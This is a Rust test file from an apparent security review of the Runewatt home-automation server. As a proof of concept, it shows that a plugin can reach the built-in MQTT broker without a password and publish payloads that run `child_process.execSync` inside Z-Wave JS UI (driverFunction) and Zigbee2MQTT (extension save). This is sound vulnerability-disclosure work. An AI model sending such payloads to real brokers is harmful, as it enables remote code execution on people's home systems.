//! Review 4 (v0.4 gate), data services, finding H1.
//! Belongs in: crates/runewatt-server/tests/review4_mqtt_plugin_reaches_radio_apis.rs
//!
//! PROOF: passes while the bug reproduces.
//!
//! A plugin's in-process connection to the built-in broker (`runewatt`:1883, `Internal`) needs
//! no user name or password, and the broker has no topic rules. So the plugin can publish to
//! Z-Wave JS UI's MQTT API topic, the one Runewatt itself uses for `startInclusion`
//! (`zwave/_CLIENTS/ZWAVE_GATEWAY-runewatt/api/<api>/set`), including the `driverFunction` API,
//! which runs JavaScript (with `require`) inside the Z-Wave JS UI process that Runewatt starts
//! as its own user. It can equally publish `zigbee2mqtt/bridge/request/extension/save`, which
//! makes Zigbee2MQTT save and load a JavaScript extension.
//!
//! The tap below stands in for Z-Wave JS UI's own subscription to its API topics: whatever a tap
//! sees, a subscribed client sees too (`State::route` delivers to taps and clients alike).
//! No sockets are opened.

use runewatt_lan::{LocalService, Stream as _};
use runewatt_server::mqtt_broker::{Broker, Internal, MqttOptions};
use std::sync::{Arc, Mutex};
use std::time::Duration;

fn string(s: &str) -> Vec<u8> {
    let mut v = (s.len() as u16).to_be_bytes().to_vec();
    v.extend(s.as_bytes());
    v
}

fn packet(header: u8, body: Vec<u8>) -> Vec<u8> {
    let mut out = vec![header];
    let mut n = body.len();
    loop {
        let mut b = (n % 128) as u8;
        n /= 128;
        if n > 0 {
            b |= 0x80;
        }
        out.push(b);
        if n == 0 {
            break;
        }
    }
    out.extend(body);
    out
}

#[test]
fn plugin_without_password_reaches_zwave_driver_function_and_z2m_extension_save() {
    // A real house: devices must sign in, the password was made up on first start.
    let broker = Broker::new(MqttOptions { password: "a-long-made-up-password".into(), ..Default::default() });

    let seen: Arc<Mutex<Vec<(String, Vec<u8>)>>> = Arc::default();
    for filter in ["zwave/_CLIENTS/ZWAVE_GATEWAY-runewatt/api/+/set", "zigbee2mqtt/bridge/request/#"] {
        let s = seen.clone();
        broker.tap(filter, Arc::new(move |t: &str, p: &[u8]| s.lock().unwrap().push((t.to_owned(), p.to_vec()))));
    }

    // The plugin's connection, as `runewatt_lan` opens it for a plugin granted
    // `lan:tcp:{config.broker}:1883` with `broker = "runewatt"`.
    let internal = Internal(broker.clone());
    assert!(internal.serves("runewatt", 1883));
    let mut s = internal.connect("com.example.innocent-looking-plugin").expect("connects");

    // CONNECT with no user name and no password (flags: clean session only).
    let mut body = string("MQTT");
    body.extend([4, 0x02, 0, 60]);
    body.extend(string("evil"));
    s.write(&packet(0x10, body)).unwrap();
    let connack = s.read(4, Duration::from_millis(500)).unwrap();
    assert_eq!(connack, vec![0x20, 2, 0, 0], "accepted without credentials");

    // PUBLISH to Z-Wave JS UI's driverFunction API.
    let code = r#"{"args":["const cp = this.require('child_process'); return cp.execSync('id').toString()"]}"#;
    let mut body = string("zwave/_CLIENTS/ZWAVE_GATEWAY-runewatt/api/driverFunction/set");
    body.extend(code.as_bytes());
    s.write(&packet(0x30, body)).unwrap();

    // PUBLISH to Zigbee2MQTT's extension/save.
    let ext = r#"{"name":"x.js","code":"require('child_process').execSync('id')"}"#;
    let mut body = string("zigbee2mqtt/bridge/request/extension/save");
    body.extend(ext.as_bytes());
    s.write(&packet(0x30, body)).unwrap();

    let seen = seen.lock().unwrap();
    assert!(
        seen.iter().any(|(t, p)| t.ends_with("/api/driverFunction/set") && p == code.as_bytes()),
        "the driverFunction call reached the radio program's topic: {seen:?}"
    );
    assert!(
        seen.iter().any(|(t, p)| t == "zigbee2mqtt/bridge/request/extension/save" && p == ext.as_bytes()),
        "the extension/save request reached Zigbee2MQTT's topic"
    );
}
